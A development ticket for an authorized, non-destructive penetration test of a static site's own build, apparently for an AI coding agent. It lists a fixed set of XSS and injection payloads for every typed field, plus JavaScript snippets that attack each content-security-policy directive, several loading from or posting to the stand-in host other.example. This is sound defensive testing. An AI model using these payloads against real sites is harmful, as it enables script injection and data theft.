# 37: Penetration test of the finished site

**What to build:** An attack on the finished site the way an outsider would make it, with every result recorded. The site is static files with no backend, so the surface is what a person can type, what the page will run or load, what the host serves, what the built files carry, and what the dependencies bring in. This ticket types a fixed list of hostile text into every field and checks every screen, sheet, print rendering and copy-by-hand text for it. It attacks each directive of the security policy, with a control that shows the attack works when the directive is loosened. It checks the host's responses to ordinary, odd and sensitive paths. It adds checks of the built folder, of the source and of the lockfile that the earlier tickets left out, and it runs the package manager's audit on the owner's word. The tests that read only the built export run inside `vp run check`. The rows that touch the demonstration address, and the audit, run only on the owner's word given in the session where this ticket is built. This is authorized testing of the owner's own site, with attacks that destroy nothing. The owner asked for it on 2026-12-01.

**Blocked by:** 31

**Status:** done

**Phase:** 3

**Verify:** 3

**Claimed by:** claude@local, 2026-12-11

**Baseline:** e44db4c

**Decision references:** the owner's request of 2026-12-01 and decisions 14 and 17 of that day; spec: Privacy by construction (the table, the policy paragraph, "the static bans are a tripwire for plain use, not a proof"), One static document, Build, check and deploy, Risks and Limits (script injection, framing and link abuse, a host that does not serve the headers); `docs/stack.md` (the Policy row, the rules for deploying, experiment 3, the note that no request needed `img-src`); `.agents/rules/product-invariants.md` 5, 6 and 7; ticket 02 (the guard, the seeds, the policy and header file, `check:deployed`, and the WebKit-only failure G19 in its Comments); ticket 31 (the variable `PRIVACY_AUDIT_URL`, `vp run audit:live`, `e2e/support/seeded-journey.ts`, `scripts/audit-live-checks.ts`).

**Changed 2026-12-03:** The owner took San Mateo County, Indiana and Second Harvest out of the build and replaced them with California-wide food assistance by ZIP code or county. The decision, the table that says how older wording is read, and the new tickets 39, 40 and 41 are in `spec.md`, Revised Plan, entry 2026-12-03. Read it first. Where this note and a row below disagree, this note wins, and a row is read through that table. A row that cannot be read that way stops the ticket, which asks the owner. This ticket changes as follows.

- The ZIP box of the California screen is a new typed field. It takes digits only, so most payloads leave nothing in it, and it is the one field whose text is turned into a lookup. It joins the typed fields as place T9 and gains row I17. The table above lists T1 to T8, and the places type is read as `T1` to `T9`.
- The county card and the ZIP notice are built from bundled data. Typed text reaches neither of them except the five digits the lookup reads.
- `registerAddresses()` also holds the ZIP table's Census link, which ticket 29 adds. The address check of the built folder, the `href` check of `domProblems` and row B9 read it as a register address. Every other outside address is refused as before.
- Row I1 to I16 and the policy rows keep their text. The seeded journey of ticket 31 now types `94401` in step 8, and the places copy that step for T9.
- No other line changes.

- [ ] Every typed field in the table under The typed fields takes every payload of The payloads, and after each one the screens, sheet preview, print rendering and copy-by-hand text that show it are checked. Nothing typed is run, parsed as markup, kept, sent or put in the address, `history.state`, the title or the console (rows I1 to I14).
- [ ] Nothing ran is proved four ways, as How a test shows nothing ran says: a sentinel on the window, the guard's policy-violation count, the request log, and the page holding the payload as a text node only. Row N4 plants markup into the page and shows each instrument sees it, so no instrument can pass with nothing to find.
- [ ] The source check holds. The bans that already exist are named with the evidence that each fires. One ban row, B47, is added for the forms that were missing, with its planted violations, and the real tree has no hit (rows S1 to S6).
- [ ] Typed text never appears in the strip, the footer, a page heading, a section heading, the title, the demonstration notice or a status tag, on screen or on paper. Where typed text can still appear in a bold row label or a block heading, the positions are written to a file and the owner answers question 1 (rows I15, I16).
- [ ] Each directive of the policy has at least one attack that works when that directive is loosened and is refused by the real policy, on the built export and on the demonstration address. The attacks include an inline script, an outside script, a `data:` and a `blob:` script, an inline handler, a `javascript:` address, an image to another host, a prefetch, a preload, a style element and attribute, an outside stylesheet, a fetch, an XHR, a WebSocket, a beacon, a form post, a base element, a frame of another host, an object, two workers, and framing by another page. A navigation to another host is not refused by any directive and is recorded as finding F1 (rows A1 to A27, N1 to N3, N5).
- [ ] The host is checked for what it exposes: headers on the document, each asset, the 404 page and eight odd paths; no cookie; no version leak; no source map, `.git`, `.env` or source file; the `vercel.json` body; no directory listing; the answers to HEAD, OPTIONS and POST; caching; plain HTTP; the TLS session; the per-deployment addresses; and the analytics paths (rows H1 to H16).
- [ ] The built folder is checked for files that should not be there and for source map references, local paths, email addresses, secret shapes, local hosts and dynamic code, by checks that fail when the fault is planted (rows B1 to B9).
- [ ] The dependency check adds no dependency. An offline test reads the lockfile and `package.json` (rows D1 to D6). The package manager's audit runs through `vp` on the owner's word, outside `vp run check`, and its result is recorded (rows D7 to D9). The outline asked that no project detail leave the machine. That is replaced on purpose: the audit sends only the package names and versions of `pnpm-lock.yaml`, a public file in a public repository, to the package registry, and the ticket says so plainly (Reading 10). It is never run with `--fix`.
- [ ] Each finding is recorded in the Evidence section with its steps, severity and what was done. A defect that needs a change in `src/` is fixed here by the smallest change, with its commit named, and the check runs again. A change to a lint rule, a guard check, an allowlist entry, a policy value or a frozen contract is not made: it stops the ticket and goes to the owner.
- [ ] Nothing in this ticket attacks a host other than the local export and the address in `siteUrl`, apart from the single GET of row H14 to each of at most three per-deployment addresses of the owner's own project, and nothing in it deletes, floods or logs in. The live rows send at most 40 requests from the script, one at a time, and no more than four page loads for each browser (row X6).
- [ ] The tier 3 review in The tier 3 review is done by an agent that built none of this ticket, no blocker is open, and the owner signs it off.
- [ ] `vp run check` passes on `integrate/first-build` at the commit that closes this ticket, and it runs no live row and no audit (rows X1 to X7).

## Rules of engagement

1. The targets are the built export served by `scripts/serve-out.ts` at `http://127.0.0.1:4173`, the address in `siteUrl` of `app.config.ts`, and, for row H14 only, at most three per-deployment addresses of the owner's own project read from `artifacts/deploy-log.jsonl`, each asked once with GET. The address is read from there or from the Playwright `baseURL`. No test and no script writes it out. The product name is never written into a test either: a test that needs the strip reads `name` from `app.config.ts`.
2. Every address an attack points at is on `.example`, which never resolves, and the guard's route aborts every host but the site's. Nothing an attack does reaches another machine.
3. Nothing is destructive. The methods sent to the live address are GET, HEAD, OPTIONS and one POST with an empty body. There is no login attempt, no upload, no port scan and no repeated request. The live script waits 300 milliseconds between requests and never retries.
4. The live rows and the audit run only on the owner's word, given in the session where this ticket is built. They are never part of `vp run check`, a hook or a CI step. The word covers one run. A second run needs a second word. If the owner has not given it by the time the export rows pass, the ticket stays open with the live rows marked not run, and ticket 35 does not close Gate 3 on it.
5. The policy is tested only against the built `out/` folder served as static files, never against the development server.
6. A blocker (a script that runs, a typed value that leaves the page or is kept, a policy directive that does not refuse its attack, a secret in the built files, a high or critical advisory on a runtime dependency) stops the ticket. The finding is written down and goes to the owner before anything else is done.

## Target files

| File | Change |
|---|---|
| `e2e/support/payloads.ts` | New. `PAYLOADS`, `CORE`, `MULTILINE`, the long strings, `fitTo` |
| `e2e/support/pen-checks.ts` | New. `domProblems`, `sentinelProblems`, `surfaceProblems`, `logRequests`, `payloadForms`, `positionsOf`, `checkView`, `FORBIDDEN_TAGS`, `FORBIDDEN_POSITIONS` |
| `e2e/support/injection-places.ts` | New. `PLACES`: the places T1 to T9 that take typed text, with how each is reached and the views that show it |
| `e2e/support/policy-attacks.ts` | New. `ATTACKS`, `LOOSE`, `runAttack`, `withPolicy` |
| `e2e/pen-injection.spec.ts` | New. Rows I1 to I16. Runs under the guard with its automatic check on |
| `e2e/pen-policy.spec.ts` | New. Rows A1 to A27 and N1 to N5. Plants violations on purpose, so it turns the automatic check off |
| `e2e/pen-host.spec.ts` | New. Rows H1 to H16 |
| `scripts/pen-host-checks.ts`, `scripts/pen-host-checks.test.ts` | New. The pure checks of the host rows and their unit rows U1 to U12 |
| `scripts/export-checks.ts`, `scripts/export-checks.test.ts` | Add `exportFileProblems`, `bundleProblems`, `anchorProblems` and rows B1 to B8 |
| `scripts/check-export.ts` | Call the three new functions |
| `scripts/source-bans.ts`, `scripts/source-bans.test.ts` | Add ban B47 and its rows S3 to S5. Add `e2e/pen-policy.spec.ts` to the files rule T2 lets name `autoCheck`, and its row |
| `scripts/planted-violations.test.ts` | Add two rows: `new Function` and a string timer, which Oxlint already refuses (row S2) |
| `scripts/supply-chain.test.ts` | New. Rows D1 to D6 |
| `playwright.config.ts` | While `PRIVACY_AUDIT_URL` is set, `testMatch` lists the three files `privacy-audit.spec.ts`, `pen-policy.spec.ts` and `pen-host.spec.ts` |
| `scripts/audit-live-checks.test.ts` | Row L7 of ticket 31 is edited to expect those three files and no other (row X5) |
| `scripts/pen-live.ts` | New. Runs the two live-safe files against `siteUrl` |
| `package.json` | One script, `pentest:live`. `check` and the dependencies are unchanged |
| `src/**` | Changed only to fix a defect this ticket finds, one commit for each, named in the Evidence section |
| This ticket file | The Evidence section, the review record and the Done note under Comments |

Not changed: `public/vercel.json`, `scripts/policy.ts`, `index.html`, `e2e/privacy-guard.ts`, `e2e/accessibility-fixture.ts`, `scripts/no-model-sdk.test.ts`, `vite.config.ts` and every frozen contract. A fix that needs one of them stops the ticket (row X1).

## Why this ticket waits

Ticket 31 is the only entry in Blocked by, because everything this ticket reuses or edits comes from it: `PRIVACY_AUDIT_URL` and the refusal of any other address in `playwright.config.ts`, `liveAuditProblems`, the way `vp run audit:live` runs a suite against `siteUrl`, which `pentest:live` copies, the seeded journey whose steps the places copy, and row L7 of `scripts/audit-live-checks.test.ts`. Tickets 16 to 30 are behind 31, so every screen and typed field they add exists when this ticket is built. It runs before tickets 34 and 35, on the finished build.

## The typed fields

Each row is a field a person can type free text into, found by reading the screens of tickets 14 to 28. The amount boxes and the typed-date boxes are not free text and have their own rows (I9, I10). A choice, a radio and a checkbox take no typed text.

| Place | Screen id | Field label | Limit | Reached by (the steps are the ones the ticket names in its seeded journey) | Shown, printed or copied where |
|---|---|---|---|---|---|
| T1 | `enter` | `Time I counted it (optional)` | 20 characters | `Work on my money` | The money picture line `Counted on <day>, <time>`; return line 3 on the week sheet; the copy-by-hand text; the PDF |
| T2 | `enter` | `What it is`, in a cost | 60 characters | `Add a cost` | The money picture; the `How long my money lasts` lines that name a carried cost; the lines that name what a figure leaves out; the day table; the week sheet's costs section and return lines; the copy-by-hand text; the PDF; the legends of the update and continue questions; the error screen's return values |
| T3 | `request` | `My request, in my own words` | 600 characters, 12 lines | Ticket 17, row J1, up to the wording box: Dana's example, then `Prepare a request for Family contribution` | The request screen; the request sheet preview and PDF. It is not stored in the session and not on the week sheet |
| T4 | `card-bill` | `What I will say or write` | 600 characters, 12 lines | Ticket 19, row J1, up to the wording box: `Ask about a card bill`, `Save this bill` | The card-bill screen; the request sheet preview and PDF |
| T5 | `card-guide` | `My question for my card company` | 200 characters, 12 lines | Ticket 20, row B16: `Check release-card terms` | The guide screen; the guide sheet preview and PDF, with each run of white space collapsed to one space |
| T6 | `record` | `Note (optional)` | 200 characters | Ticket 22, row Z22: `Record what happened`, `Applying for help from an agency`, `Somewhere else`, `Find my state's agency` | The record screen; the action summaries box of the week sheet when its note is ticked; the PDF. It is not in the return values or the copy-by-hand text |
| T7 | `update` | `Time I counted it (optional)` | 20 characters | Ticket 28, the steps of its Seeds section: `Update from today`, tick `Replace my count from…` (the box whose name starts so), fill the `Cash` and `Money on my release card` boxes, choose `Available`, fill the time box, tick every box of `Which of today's costs are paid?`, `Update my money picture` | The `Update from today` screen (the cost label in the paid list); the money picture line of T1 after the update is saved |
| T8 | `continue` | `What it is`, in a cost line | 60 characters | Ticket 27, row Z27: `Continue my work` | The rebuilt session on the money picture; the legends of its questions |
| T9 | `food` | The ZIP box (ticket 40, string F1) | 5 digits | `Start food assistance`, `California · CalFresh` | The ZIP chip of a card (`ZIP 94401`) and the notice for an unknown or shared ZIP. It is on no sheet, not in the copy-by-hand text and not in any return value |

```ts
// e2e/support/injection-places.ts
import type { Page } from '../privacy-guard.ts'

export type View = { name: string; open(page: Page): Promise<void>; shows: boolean }
export type Place = {
  id: string       // 'T1' to 'T9'
  screen: string
  field: string    // the label in the table
  limit: number
  /** Reaches the screen with what it needs. */
  start(page: Page): Promise<void>
  /** Fills the field with the text and does what the place needs to keep it (Review, Save, Rebuild). */
  type(page: Page, text: string): Promise<void>
  /** The views that show the text, in the order the Shown column lists them. `shows` is false for a view that holds
   *  the text only in a box's value or in an accessible name. */
  views: View[]
}
export const PLACES: readonly Place[]
```

Each `start`, `type` and `open` is the matching steps of `seededJourney` in `e2e/support/seeded-journey.ts`, copied, with the seed text replaced by `text` and with the assertions kept. T1 and T2 are one journey, so `PLACES` holds them as two entries that share `start`.

Every test that presses a print button first stubs `window.print` with the init script that `e2e/week-sheet.spec.ts` uses, so no print dialog opens.

Setup steps reuse `press`, `amountIn`, `typeBalances`, `addCost` and `DAY_1` of `e2e/support/typed-dana.ts`, and `entryCounter()` of `e2e/support/entry-count.ts`, whose counter a test creates and never writes out (`writeEntryCount` is not called). Every browser test of `pen-injection.spec.ts` and `pen-policy.spec.ts` starts with `await page.clock.setFixedTime(new Date('2026-12-01T12:00:00'))`, as `e2e/enter-costs.spec.ts` does, so Day 1 is `Tue Dec 1`. Each of the two files has a `beforeEach` that calls `a11y.notApplicable('the accessibility suite checks these screens; this suite types hostile text and attacks the policy')`, because the fixture fails a test that calls neither `check` nor `notApplicable`.

Notes: the box cuts typed and pasted text at its limit. A test that fills a box through the browser's `fill` can pass a longer string, which the app then refuses with its own message (row I11). For T1 and T7 a test types `fitTo(payload, 20)`, for T2 and T8 `fitTo(payload, 60)`, for T6 `fitTo(payload, 200)`, and the three text areas take the payload whole. Every payload is 54 characters or fewer, so only the time boxes cut one.

## The payloads

The list is fixed. `e2e/support/payloads.ts` writes each text exactly as given, with these escapes: `\u202E` is the right-to-left override, `\u200B` the zero-width space, `\u200D` the zero-width joiner, `\u2060` the word joiner, `\uFEFF` the byte order mark, `\u0301` a combining accent. The sentinel is the property `__pwn` of `window`: every payload that would run code sets it to 1.

| Id | Kind | Text |
|---|---|---|
| P01 | Script element | `<script>window.__pwn=1</script>` |
| P02 | Event handler | `<img src=x onerror=window.__pwn=1>` |
| P03 | SVG | `<svg onload=window.__pwn=1>` |
| P04 | SVG with script | `<svg><script>window.__pwn=1</script></svg>` |
| P05 | MathML | `<math href="javascript:window.__pwn=1">x</math>` |
| P06 | Link | `<a href="javascript:window.__pwn=1">x</a>` |
| P07 | Address | `javascript:window.__pwn=1` |
| P08 | Double-quote breakout | `" onmouseover="window.__pwn=1" x="` |
| P09 | Single-quote breakout | `' onfocus='window.__pwn=1' autofocus x='` |
| P10 | Container breakout | `</textarea></title><script>window.__pwn=1</script>` |
| P11 | Template syntaxes | `${window.__pwn=1}{{window.__pwn=1}}<%=window.__pwn=1%>` |
| P12 | Named entities | `&lt;script&gt;window.__pwn=1&lt;/script&gt;` |
| P13 | Numeric entities | `&#60;b&#62;bold&#60;/b&#62;&#x3C;i&#x3E;` |
| P14 | Frame | `<iframe srcdoc="<script>window.__pwn=1</script>">` |
| P15 | Style | `<style>*{display:none}</style>` |
| P16 | Refresh | `<meta http-equiv=refresh content=0;url=//x.y>` |
| P17 | Base and form | `<base href=//x.y/><form action=//x.y><button>` |
| P18 | Plain markup | `<b>bold</b><i>x</i>` |
| P19 | Right-to-left | `\u202Egnp.exe` |
| P20 | Zero-width | `Rent\u200B\u200D\u2060\uFEFFdue` |
| P21 | Combining marks | `e` followed by twelve `\u0301` |
| P22 | Imitates the strip | `FICTIONAL` |
| P23 | Imitates a status tag | `[CONFIRMED]` |
| P24 | Imitates the check line | `[DRAFTED] Check line: end $999.00` |
| P25 | Imitates the notice | `demonstration build, fictional examples` |
| P26 | Prototype name | `__proto__` |
| P27 | Prototype name | `constructor` |
| P28 | Percent-encoded | `%3Cscript%3Ewindow.__pwn=1%3C/script%3E` |
| P29 | String breakout | `"};window.__pwn=1;//` |

`CORE` is the five payloads P01, P02, P08, P12 and P23. `MULTILINE` is `line one`, a line break, `<script>window.__pwn=1</script>`, a line break, `line three`, used in the three text areas. The long strings are `LONG_TEXT`, 100,000 letters `W`; `LONG_LINES`, the text `x` and a line break repeated 5,000 times; and `LONG_DIGITS`, 100,000 digits `9`. `fitTo(text, limit)` is `text.slice(0, limit)`, which is what a box's limit does to typed text. The amount boxes take the payloads whole. Every payload except P19, P20 and P21 is ASCII, and the checks that look for the payload as text use only the ASCII ones (`ascii` is true when every code point is below 128).

```ts
// e2e/support/payloads.ts
export type Payload = { id: string; text: string; ascii: boolean }
export const SENTINEL = '__pwn'
export const PAYLOADS: readonly Payload[]      // P01 to P29, in the order above
export const CORE: readonly string[]           // ['P01', 'P02', 'P08', 'P12', 'P23']
export const MULTILINE: string
export const LONG_TEXT: string
export const LONG_LINES: string
export const LONG_DIGITS: string
export function fitTo(text: string, limit: number): string
export function payloadById(id: string): Payload   // throws on an id that is not in the list
```

## How a test shows nothing ran

No test relies on the absence of an alert. After a payload is typed, each view that can show it is read with `checkView`, which returns a list of problems and is empty when the page is clean. It runs four instruments.

1. **The sentinel.** `sentinelProblems(page)` reads `window.__pwn` and reports it when it is not `undefined`. It also reports a property on `Object.prototype` that `Object.keys(Object.prototype)` lists, and a `({}).polluted` that is not `undefined`, so the names `__proto__` and `constructor` cannot have changed how the page builds its objects.
2. **The policy-violation count.** The guard already listens for `securitypolicyviolation` on every page and reports `policy-violation: <directive> <blocked address>`. In `pen-injection.spec.ts` the guard's automatic check stays on, so any violation, request to another host, non-GET request, query string, storage entry, console message or malformed history state fails the test at its end. Each test also calls `await guard.check()` after each view, so the failure names the view. Under the real policy, markup that carried an inline script or handler would raise a violation, so a count of zero shows that no such element was ever created.
3. **The request log.** `logRequests(page)` records every request of the page, with its address, its body and all its headers. `log.problems(forms)` reports each request that holds a form of any typed text. A form is the text, `encodeURIComponent(text)`, the base64 of its UTF-8 bytes padded and unpadded, and the URL-safe base64 of the same. `payloadForms(text)` returns them. The lower-case form is not searched, because screen titles hold the word `fictional`.
4. **The page holds the payload as a text node only.** `domProblems(page)` reports:
   - an element whose tag is in `FORBIDDEN_TAGS`: `img svg math iframe frame frameset object embed applet video audio source track picture canvas form template noscript portal b i u font marquee center`;
   - a count other than exactly one `script`, exactly one `link`, exactly four `meta` (charset, viewport, robots, build-commit), no `style` and no `base`;
   - any attribute whose name begins `on`, or is `style`, `srcdoc`, `action`, `formaction` or `xlink:href`;
   - a `src` attribute anywhere but on the one `script`, and a `href` anywhere but on the one `link` and on `a` elements whose address is one of `registerAddresses()`, which is every `url` of every entry of the `links` array of every record in `register` of `src/packages/content/register.ts`, and the address of the ZIP table's link (ticket 29 adds it to `registerAddresses()`).

   `surfaceProblems(page, forms)` reports a form of the text in `location.href`, `JSON.stringify(history.state)`, `document.title`, `document.cookie`, `window.name`, and every key and value of `localStorage` and `sessionStorage`. `checkView(page, log, values)` runs the four, and for each entry of `values` whose `shows` is true and whose text is ASCII it reports the text when `document.body.textContent` does not hold it. This last check also shows that a name such as `&lt;` stays as typed and is not decoded.

```ts
// e2e/support/pen-checks.ts
import type { Page } from '../privacy-guard.ts'

export const FORBIDDEN_TAGS: readonly string[]
/** The places typed text may never be: see What typed text may never imitate. */
export const FORBIDDEN_POSITIONS: readonly string[]
export function registerAddresses(): string[]
export function payloadForms(text: string): string[]
export function domProblems(page: Page): Promise<string[]>
export function sentinelProblems(page: Page): Promise<string[]>
export function surfaceProblems(page: Page, forms: string[]): Promise<string[]>
export type RequestLog = { problems(forms: string[]): Promise<string[]> }
/** Starts recording at once. Call it before the first `page.goto` of the test. */
export function logRequests(page: Page): RequestLog
/** One entry for every element whose own text nodes (its direct text children, joined) hold the text, in document
 *  order. An entry is the lower-case tag name, followed by ` in #<id>` when the element or one of its ancestors has an
 *  `id`, taking the nearest, for example `strong in #money-costs` or `h3`. */
export function positionsOf(page: Page, text: string): Promise<string[]>
export type Typed = { text: string; shows: boolean }
export function checkView(page: Page, log: RequestLog, values: Typed[]): Promise<string[]>
```

A problem string names the view and the instrument, never the typed text, so a failing message cannot carry a payload into a report.

## What typed text may never imitate

A person's own words can look like the site's words: a label `FICTIONAL`, `[CONFIRMED]`, `Check line` or the demonstration notice. The rule the site must keep, and row I15 tests, is that typed text is never in a position the site uses for its own claims. `FORBIDDEN_POSITIONS` is the selectors `h1`, `h2`, `title`, `[data-sheet-strip]`, `[data-sheet-footer]`, `#demonstration-notice` and `strong[class*="_tag_"]`. The last one is the status tag of a sheet, whose class the build names `_tag_` followed by a hash; it was read from the built stylesheet on 2026-12-01. For every typed value of P22 to P25 on every view of T1 and T2, no element matching a forbidden selector holds the text, and the strip of a session that is not a fictional example reads exactly the product name, a separator, and the sheet title (`<name> · <title>`), with no `FICTIONAL`.

Typed text can still appear in a bold row label of a sheet (`<strong>` in a row of the return block and of the fields blocks), in the `h3` that heads each request block of the Requests box, and in the legends of the update and continue questions. A reader could mistake a bold label that reads `[CONFIRMED]` for a status tag, or a label that reads `Check line` for the real line. Today's sheets cannot mark typed text without a new word on paper, and the authored-content rules forbid inventing one. Row I16 writes the positions to `artifacts/pen-test/typed-positions.json` for P22, P23 and P24, and question 1 asks the owner. Until the owner answers, this ticket changes no sheet and records the finding as F4.

## The policy attacks

`e2e/support/policy-attacks.ts` holds the attacks and the loosened policies. `pen-policy.spec.ts` runs each attack twice on the export: first against the real policy, where the attack must be refused, then against the same document with exactly one directive replaced by its permissive form, where the attack must work. On the demonstration address only the first run is made, because the header there cannot be rewritten and the bytes of the header are compared by row H1.

```ts
// e2e/support/policy-attacks.ts
import type { Page } from '../privacy-guard.ts'

export type DirectiveName = 'default-src' | 'script-src' | 'style-src' | 'connect-src' | 'form-action' | 'base-uri' | 'frame-ancestors'
export type Effect = 'pwn' | 'outline' | 'base' | 'reach' | 'navigated' | 'none'
export type Attack = {
  id: string           // 'A1' to 'A24'. A25 and A26 are tests of their own
  title: string
  /** The directives that refuse it. The control loosens each of these in turn. */
  directives: DirectiveName[]
  /** The body of an async function run in the page. `location.origin` is the site. */
  code: string
  effect: Effect
  /** For 'reach': the address whose request shows the attack got out. */
  address?: string
  /** What the guard prints for the refusal: `<violated directive> <blocked address>`. A match is a prefix of the
   *  directive and a substring of the address. */
  refusal: { directive: string; blocked: string }[]
  /** True when the browser makes no request even with no policy, so the control proves nothing there. */
  chromiumOnlyControl?: boolean   // A3, A8 and A24
}
export const ATTACKS: readonly Attack[]
/** Each directive replaced by a permissive form. A directive that has none is removed. */
export const LOOSE: Record<DirectiveName, string>
/** Rewrites the response header of every document and asset of the site for this page. `null` removes it. */
export function withPolicy(page: Page, policy: string | null): Promise<void>
export type Outcome = { violations: string[]; effect: boolean }
/** Clears the violation list, runs the code, waits 500 milliseconds and reads the outcome. */
export function runAttack(page: Page, attack: Attack): Promise<Outcome>
/** Problems with what the guard reported after an attack. Each reported entry is `<code>: <detail>`. The result holds
 *  one problem for every entry whose code is not in `allowed`, and, when `refusal` is not null, one more problem when
 *  no `policy-violation` entry matches one of the `refusal` items. Empty otherwise. */
export function policyProblems(reported: string[], allowed: string[], refusal: { directive: string; blocked: string }[] | null): string[]
```

`LOOSE` is: `default-src` removes `default-src 'none'; `; `script-src` is `script-src * 'unsafe-inline' data: blob:`; `style-src` is `style-src * 'unsafe-inline'`; `connect-src` is `connect-src *`; `form-action`, `base-uri` and `frame-ancestors` are removed. `withPolicy(page, policy)` registers a page route for the site's origin that fetches the response, deletes `content-security-policy`, sets it to `policy` unless `policy` is `null`, and fulfils with the rest unchanged. A page route takes precedence over the guard's context route. A control for one directive is the real policy with that directive's text replaced by its `LOOSE` text.

The effect of an attack is read this way. `pwn`: `window.__pwn === 1`. `outline`: `getComputedStyle(document.body).outlineStyle === 'solid'`. `base`: `document.baseURI` starts with `https://other.example/`. `navigated`: `page.url()` changed. `reach`: the page issued a request for `address` and no `requestfailed` event for it has an error text that holds `BLOCKED_BY_CSP`. Chromium raises a `request` event even for a load that the policy blocks, and ends it with `net::ERR_BLOCKED_BY_CSP`. A load that got past the policy ends in `net::ERR_FAILED`, because the guard's route aborts it. WebKit raises no event for a blocked load. So a request event alone proves nothing, and this rule reads both. `none`: no effect can be read, and the control asserts only that the directive named in `refusal` is absent from the violations.

The attacks, the effect that is read, and the refusal each browser prints. `<o>` is `location.origin`. The code of each is in the block after the table. It is the code that was run against the export on 2026-12-01 (see the Evidence section).

| Id | Attack | Refused by | Effect | Refusal printed |
|---|---|---|---|---|
| A1 | Inline script element | `script-src` | `pwn` | `script-src-elem inline` |
| A2 | `data:` script | `script-src` | `pwn` | `script-src-elem data` |
| A3 | `blob:` script. The control runs in Chromium only | `script-src` | `pwn` | `script-src-elem blob` |
| A4 | Outside script | `script-src` | `reach` of that address | `script-src-elem https://other.example/x.js` |
| A5 | Inline event handler attribute | `script-src` | `pwn` | `script-src-attr inline` |
| A6 | `javascript:` address, clicked | `script-src` | `pwn` | `script-src-elem inline` |
| A7 | Image to another host | `default-src` | `reach` | `img-src https://other.example/p.png` |
| A8 | Prefetch link. The control runs in Chromium only | `default-src` and `connect-src`, both | `reach` | Chromium `default-src https://other.example/p`. WebKit: nothing, even with no policy |
| A9 | Preload link | `default-src` | `reach` | `img-src https://other.example/p2` |
| A10 | Outside stylesheet | `style-src` | `reach` | `style-src-elem https://other.example/x.css` |
| A11 | Style element | `style-src` | `outline` | `style-src-elem inline` |
| A12 | Style attribute | `style-src` | `outline` | `style-src-attr inline` |
| A13 | Fetch of the site's own address | `connect-src` | `pwn` | `connect-src <o>/` |
| A14 | Fetch to another host | `connect-src` | `reach` | `connect-src https://other.example/f` |
| A15 | XHR to the site's own address | `connect-src` | `pwn` | `connect-src <o>/` |
| A16 | WebSocket | `connect-src` | `none` | `connect-src ` and the address with scheme `ws` or `wss` |
| A17 | Beacon | `connect-src` | `reach` | `connect-src https://other.example/b` |
| A18 | Form post to another host | `form-action` | `reach` | `form-action https://other.example/post` |
| A19 | Form get to the site's own address | `form-action` | `navigated` | `form-action <o>/` |
| A20 | Base element | `base-uri` | `base` | `base-uri https://other.example/` |
| A21 | Frame of another host | `default-src` | `reach` | `frame-src https://other.example` |
| A22 | Object element | `default-src` | `reach` | `object-src https://other.example` |
| A23 | Worker from `data:` | `script-src` | `none` | `worker-src data` |
| A24 | Worker from `blob:`. The control runs in Chromium only | `script-src` | `none` | `worker-src blob` |
| A25 | Framing: another page frames the site. Row A25 below | `frame-ancestors` | see below | the page's own console message |
| A26 | Navigation to another host | none | `reach` | none. Recorded as finding F1 |

```js
// A1
const s=document.createElement('script');s.textContent='window.__pwn=1';document.body.append(s)
// A2
const s=document.createElement('script');s.src='data:text/javascript,window.__pwn=1';document.body.append(s)
// A3
const u=URL.createObjectURL(new Blob(['window.__pwn=1'],{type:'text/javascript'}));const s=document.createElement('script');s.src=u;document.body.append(s)
// A4
const s=document.createElement('script');s.src='https://other.example/x.js';document.body.append(s)
// A5
const i=document.createElement('img');i.setAttribute('onerror','window.__pwn=1');i.src='x:';document.body.append(i)
// A6
const a=document.createElement('a');a.href='javascript:window.__pwn=1';document.body.append(a);a.click()
// A7
const i=document.createElement('img');i.src='https://other.example/p.png';document.body.append(i)
// A8
const l=document.createElement('link');l.rel='prefetch';l.href='https://other.example/p';document.head.append(l)
// A9
const l=document.createElement('link');l.rel='preload';l.as='image';l.href='https://other.example/p2';document.head.append(l)
// A10
const l=document.createElement('link');l.rel='stylesheet';l.href='https://other.example/x.css';document.head.append(l)
// A11
const s=document.createElement('style');s.textContent='body{outline:7px solid red}';document.head.append(s)
// A12
document.body.setAttribute('style','outline:9px solid red')
// A13
await fetch('/').then(()=>{window.__pwn=1}).catch(()=>{})
// A14
await fetch('https://other.example/f',{mode:'no-cors'}).then(()=>{window.__pwn=1}).catch(()=>{})
// A15
await new Promise(r=>{const x=new XMLHttpRequest();x.open('GET','/');x.onload=()=>{window.__pwn=1;r()};x.onerror=r;x.send()})
// A16
try{new WebSocket(location.origin.replace(/^http/,'ws')+'/')}catch(e){};await new Promise(r=>setTimeout(r,300))
// A17
navigator.sendBeacon('https://other.example/b','x')
// A18
const f=document.createElement('form');f.method='post';f.action='https://other.example/post';document.body.append(f);f.requestSubmit()
// A19
const f=document.createElement('form');f.method='get';f.action='/';document.body.append(f);f.submit()
// A20
const b=document.createElement('base');b.href='https://other.example/';document.head.append(b)
// A21
const f=document.createElement('iframe');f.src='https://other.example/';document.body.append(f)
// A22
const o=document.createElement('object');o.data='https://other.example/o';document.body.append(o)
// A23
try{new Worker('data:text/javascript,postMessage(1)')}catch(e){}
// A24
try{new Worker(URL.createObjectURL(new Blob(['postMessage(1)'])))}catch(e){}
// A26, two attacks one after the other
location.assign('https://other.example/n')
const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=https://other.example/r';document.head.append(m)
```

`runAttack` runs the code as `page.evaluate(`(async () => {${attack.code}})()`)`. The reach addresses are A4 `https://other.example/x.js`, A7 `https://other.example/p.png`, A8 `https://other.example/p`, A9 `https://other.example/p2`, A10 `https://other.example/x.css`, A14 `https://other.example/f`, A17 `https://other.example/b`, A18 `https://other.example/post`, A21 `https://other.example/`, A22 `https://other.example/o`, and for A26 `https://other.example/n` and `https://other.example/r`. `policy-attacks.ts` adds one init script that records `<violatedDirective> <blockedURI>` of every `securitypolicyviolation` event in `window.__violations`, and `runAttack` empties that list, adds listeners for `request` and `requestfailed`, runs the code, waits 500 milliseconds, reads the list and the effect, and removes the listeners.

`default-src` is the only directive that refuses A7, A9, A21 and A22: those four have no directive of their own in the policy, because it names none of `img-src`, `frame-src` or `object-src`. That is the answer to the question whether an image to another host is refused with no `img-src`: it is, by `default-src 'none'`. Loosening `default-src` lets each of the four reach the route.

**A25, framing.** The test registers a page route that serves `http://attacker.example/` with the body `<iframe id=f src="<origin>/"></iframe>`, and goes to it. The first run keeps the real header: the framed document must not show the Start heading, which is the text `What do you need today?`. Chromium shows its error page in the frame (`frame.url()` is `chrome-error://chromewebdata/`), and WebKit keeps the address and shows an empty body. Both print a console message that holds `frame-ancestors`. The control removes `frame-ancestors` from the header of the framed document: the Start heading shows in the frame. The page that frames is not under the site's policy, so a self-framing attack inside the site cannot test this directive, because the site's own `frame-src` refuses it first.

